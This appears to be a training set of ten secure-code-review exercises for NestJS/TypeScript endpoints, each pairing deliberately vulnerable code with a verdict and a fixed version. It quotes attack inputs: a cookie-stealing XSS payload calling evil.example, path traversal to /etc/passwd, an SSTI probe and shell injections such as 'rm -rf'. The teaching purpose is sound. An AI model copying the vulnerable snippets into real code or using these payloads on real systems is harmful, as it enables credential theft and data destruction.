# Security — Exercises

## Exercise 1

### Question

```typescript
@Get('files')
async getFile(@Query('path') filePath: string): Promise<StreamableFile> {
  const absolute = `/var/app/uploads/${filePath}`;
  const stream = createReadStream(absolute);
  return new StreamableFile(stream);
}
```

Is there a security issue with this endpoint?

### Answer

**Verdict: Block — path traversal vulnerability.**

- `filePath` is user-controlled and concatenated directly into the file path with no sanitization.
- An attacker can supply `../../etc/passwd` to read arbitrary files on the server.
- Fix: resolve the path with `path.resolve`, then assert it starts with the expected base directory before opening the file.
- Validation must be allowlist-based (known-good prefix), not denylist-based (stripping `..`).

### Revised Code

```typescript
import { resolve } from 'path';

const BASE_DIR = '/var/app/uploads';

@Get('files')
async getFile(@Query('path') filePath: string): Promise<StreamableFile> {
  const absolute = resolve(BASE_DIR, filePath);
  if (!absolute.startsWith(BASE_DIR + '/')) {
    throw new ForbiddenException('Invalid file path');
  }
  const stream = createReadStream(absolute);
  return new StreamableFile(stream);
}
```

---

## Exercise 2

### Question

```typescript
@Get('users/:id/orders')
@UseGuards(JwtAuthGuard)
async getUserOrders(@Param('id') userId: string) {
  return this.ordersService.findByUserId(userId);
}
```

A reviewer notices this endpoint is protected by `JwtAuthGuard`. Is that sufficient?

### Answer

**Verdict: Block — missing object-level authorization.**

- `JwtAuthGuard` confirms the caller is authenticated but does not verify they own the requested `userId`.
- Any authenticated user can enumerate other users' orders by changing `:id`.
- Fix: extract the caller's ID from the JWT payload (e.g., `@CurrentUser()`) and assert it equals `userId`, or enforce the filter inside the service using the authenticated identity.
- Authorization must be checked at the data level, not just the route level.

### Revised Code

```typescript
@Get('users/:id/orders')
@UseGuards(JwtAuthGuard)
async getUserOrders(
  @Param('id') userId: string,
  @CurrentUser() caller: AuthUser,
) {
  if (caller.id !== userId) {
    throw new ForbiddenException();
  }
  return this.ordersService.findByUserId(userId);
}
```

---

## Exercise 3

### Question

```typescript
async searchUsers(query: string): Promise<User[]> {
  return this.db.query(
    `SELECT * FROM users WHERE name LIKE '%${query}%'`,
  );
}
```

What is the issue and how should it be fixed?

### Answer

**Verdict: Block — SQL injection.**

- `query` is interpolated directly into the SQL string; an attacker can terminate the string and append arbitrary SQL.
- Fix: use parameterized queries — e.g., `SELECT * FROM users WHERE name LIKE $1` with `['%' + sanitizedQuery + '%']` passed as a bound parameter.
- No string concatenation should ever appear in a SQL statement where a bind variable can be used instead.

### Revised Code

```typescript
async searchUsers(query: string): Promise<User[]> {
  return this.db.query(
    `SELECT * FROM users WHERE name LIKE $1`,
    [`%${query}%`],
  );
}
```

---

## Exercise 4

### Question

```typescript
@Post('report')
async generateReport(
  @Body('template') template: string,
  @Req() req: Request,
) {
  const rendered = nunjucks.renderString(template, { user: (req as any).user });
  return { html: rendered };
}
```

The developer argues that `nunjucks` auto-escapes output. Is there still a problem?

### Answer

**Verdict: Block — Server-Side Template Injection (SSTI).**

- Auto-escaping prevents XSS in output but does not prevent SSTI: the attacker controls the *template itself*, not just a value inside it.
- In Nunjucks, the template runs in the Node.js process and can access globals exposed to the template environment. Payloads such as `{{ process.env }}` can leak environment variables; prototype traversal tricks may expose further server internals. Direct RCE depends on which globals and custom filters are registered, but information disclosure alone is a blocker.
- Fix: never pass untrusted strings as the template source argument to `nunjucks.renderString()`. Use a fixed template file and inject user data only as context variables.

### Revised Code

```typescript
@Post('report')
async generateReport(@Req() req: Request) {
  // Template is a fixed file on disk; user data is passed only as context.
  const rendered = nunjucks.render('templates/report.njk', {
    user: (req as any).user,
  });
  return { html: rendered };
}
```

---

## Exercise 5

### Question

```typescript
@Post('login')
async login(@Body() body: LoginDto) {
  const user = await this.usersService.findByEmail(body.email);
  if (!user || user.password !== body.password) {
    throw new UnauthorizedException();
  }
  return this.authService.issueToken(user);
}
```

List every security issue visible in this snippet.

### Answer

**Verdict: Block — multiple critical issues.**

- Passwords are compared with `!==` (plain equality), meaning passwords are stored in plaintext; using `bcrypt.compare` or `argon2.verify` addresses both the plaintext-storage problem and timing attacks in one fix: those functions hash the candidate and perform a constant-time comparison internally.
- Using `===` on password strings is not constant-time and enables timing attacks; this is resolved automatically when switching to a proper hash-comparison function.
- No input validation DTO decorators are shown on `LoginDto`; without them, `body.email` and `body.password` are unvalidated.
- Error messages should not distinguish "user not found" from "wrong password" to prevent user enumeration (current behavior is fine structurally, but password exposure is the blocker).

### Revised Code

```typescript
// LoginDto with validation
export class LoginDto {
  @IsEmail()
  email: string;

  @IsString()
  password: string;
}

@Post('login')
async login(@Body() body: LoginDto) {
  const user = await this.usersService.findByEmail(body.email);
  const valid = user && (await bcrypt.compare(body.password, user.passwordHash));
  if (!valid) {
    throw new UnauthorizedException();
  }
  return this.authService.issueToken(user);
}
```

---

## Exercise 6

### Question

```typescript
@Post('webhook')
async handleWebhook(@Body() payload: any) {
  const event = plainToClass(WebhookEvent, payload);
  await this.eventBus.publish(event);
}
```

The `WebhookEvent` class has constructor logic that triggers side effects. What is the concern?

### Answer

**Verdict: Block — unsafe deserialization / object hydration from untrusted input.**

- `plainToClass` instantiates a class and runs its constructor from raw external JSON with no schema validation; if `WebhookEvent` has prototype methods or constructor side effects, an attacker-crafted payload can trigger unintended behavior.
- Untrusted payloads must be validated against a strict schema (e.g., `class-validator` decorators + `ValidationPipe`) *before* class hydration.
- `payload: any` bypasses the NestJS validation pipeline entirely; the parameter should be typed and `ValidationPipe` must be applied.

### Revised Code

```typescript
// WebhookEvent with class-validator decorators
export class WebhookEvent {
  @IsString()
  @IsNotEmpty()
  type: string;

  @IsObject()
  data: Record<string, unknown>;
}

@Post('webhook')
@UsePipes(new ValidationPipe({ whitelist: true, forbidNonWhitelisted: true }))
async handleWebhook(@Body() event: WebhookEvent) {
  await this.eventBus.publish(event);
}
```

---

## Exercise 7

### Question

```typescript
const apiKey = 'sk-prod-abc123XYZ';

@Injectable()
export class ThirdPartyClient {
  async fetch(path: string) {
    return axios.get(`https://api.example.com${path}`, {
      headers: { Authorization: `Bearer ${apiKey}` },
    });
  }
}
```

What is the security concern and what is the recommended fix?

### Answer

**Verdict: Block — hardcoded secret.**

- The API key is committed to source control in plaintext; anyone with repository access (past or present) possesses the credential.
- Fix: load the key from an environment variable or secrets manager (`this.configService.getOrThrow('THIRD_PARTY_API_KEY')`).
- The existing key must be rotated immediately; removing it from code does not expunge it from git history.

### Revised Code

```typescript
@Injectable()
export class ThirdPartyClient {
  constructor(private readonly configService: ConfigService) {}

  async fetch(path: string) {
    const apiKey = this.configService.getOrThrow<string>('THIRD_PARTY_API_KEY');
    return axios.get(`https://api.example.com${path}`, {
      headers: { Authorization: `Bearer ${apiKey}` },
    });
  }
}
```

---

## Exercise 8

### Question

```typescript
@Get('profile')
@UseGuards(JwtAuthGuard)
async getProfile(@CurrentUser() user: AuthUser, @Res() res: Response) {
  const html = `
    <html>
      <body>
        <h1>Welcome, ${user.displayName}!</h1>
        <p>Your bio: ${user.bio}</p>
      </body>
    </html>
  `;
  res.setHeader('Content-Type', 'text/html');
  return res.send(html);
}
```

A reviewer notices the endpoint is behind `JwtAuthGuard`. Is there still a security concern?

### Answer

**Verdict: Block — Cross-Site Scripting (XSS).**

- `user.displayName` and `user.bio` are interpolated directly into HTML with no escaping. Even though the values come from the authenticated user's own profile, they were originally supplied by that user and stored verbatim.
- An attacker registers with a `displayName` of `<script>document.location='https://evil.example/steal?c='+document.cookie</script>`. When any page renders that value unescaped, the script executes in the victim's browser.
- Authentication does not protect against stored XSS: the payload is injected at write time and executed at read time, potentially in another user's session if the profile is ever visible to others.
- Fix: escape all dynamic values before interpolating into HTML — use a library such as `he` or `entities` (e.g., `he.escape(user.displayName)`), or use a templating engine with auto-escaping enabled and pass data as context variables rather than building HTML strings manually.

### Revised Code

```typescript
import * as he from 'he';

@Get('profile')
@UseGuards(JwtAuthGuard)
async getProfile(@CurrentUser() user: AuthUser, @Res() res: Response) {
  const html = `
    <html>
      <body>
        <h1>Welcome, ${he.escape(user.displayName)}!</h1>
        <p>Your bio: ${he.escape(user.bio)}</p>
      </body>
    </html>
  `;
  res.setHeader('Content-Type', 'text/html');
  return res.send(html);
}
```

---

## Exercise 9

### Question

```typescript
@Get('debug/user')
async debugUser(@Query('email') email: string) {
  const user = await this.usersService.findByEmail(email);
  this.logger.log(`Debug lookup: ${JSON.stringify(user)}`);
  return user;
}
```

What are the security concerns with this endpoint?

### Answer

**Verdict: Block — PII logged and internal fields exposed.**

- `JSON.stringify(user)` dumps the full user object to logs, which likely contains PII (email, name, phone) and potentially password hashes or tokens; logs are often forwarded to third-party systems with weaker access controls.
- The response returns the raw database entity including internal fields (e.g., `passwordHash`, `internalRole`) the caller should not receive — use a response DTO or `@Exclude()` transforms.
- Log injection: if `email` contains newlines or control characters, a structured log line can be spoofed; strip or encode user input before logging.
- Debug endpoints should not exist in production; if needed, they must require elevated auth and be disabled via a feature flag.

### Revised Code

```typescript
export class UserResponseDto {
  @Expose() id: string;
  @Expose() email: string;
  @Expose() displayName: string;
  // passwordHash and internalRole are intentionally omitted
}

@Get('debug/user')
@UseGuards(JwtAuthGuard, AdminGuard) // elevated auth required
async debugUser(@Query('email') email: string): Promise<UserResponseDto> {
  if (!this.featureFlags.isEnabled('DEBUG_ENDPOINTS')) {
    throw new NotFoundException();
  }
  const user = await this.usersService.findByEmail(email);
  if (!user) {
    throw new NotFoundException();
  }
  // Log only a non-sensitive identifier; strip newlines to prevent log injection.
  this.logger.log(`Debug lookup for user id: ${user.id}`);
  return plainToInstance(UserResponseDto, user, { excludeExtraneousValues: true });
}
```

---

## Exercise 10

### Question

```typescript
import { execSync } from 'child_process';

@Get('ping')
async ping(@Query('host') host: string): Promise<string> {
  const result = execSync(`ping -c 3 ${host}`);
  return result.toString();
}
```

What is the security issue and how should it be fixed?

### Answer

**Verdict: Block — command injection.**

- `host` is interpolated directly into a shell command string. An attacker supplies `8.8.8.8; rm -rf /var/app/data` or `$(cat /etc/passwd)` and the shell executes the injected fragment with the privileges of the Node.js process.
- `execSync` passes the string to `/bin/sh -c`, so shell metacharacters (`; | && $() \`\`` backticks, etc.) are interpreted by the shell before the command runs.
- Fix: avoid shell execution entirely. Use the array-argument form of `execFile` / `spawn` which bypasses the shell and passes arguments directly to the binary — no interpolation occurs:
  ```typescript
  import { execFile } from 'child_process';
  import { promisify } from 'util';
  const execFileAsync = promisify(execFile);

  const { stdout } = await execFileAsync('ping', ['-c', '3', host]);
  ```
- Additionally, validate `host` against an allowlist (e.g., a hostname/IP regex) before passing it to any external process.

### Revised Code

```typescript
import { execFile } from 'child_process';
import { promisify } from 'util';

const execFileAsync = promisify(execFile);
const VALID_HOST = /^[a-zA-Z0-9.\-]{1,253}$/;

@Get('ping')
async ping(@Query('host') host: string): Promise<string> {
  if (!VALID_HOST.test(host)) {
    throw new BadRequestException('Invalid host');
  }
  const { stdout } = await execFileAsync('ping', ['-c', '3', host]);
  return stdout;
}
```
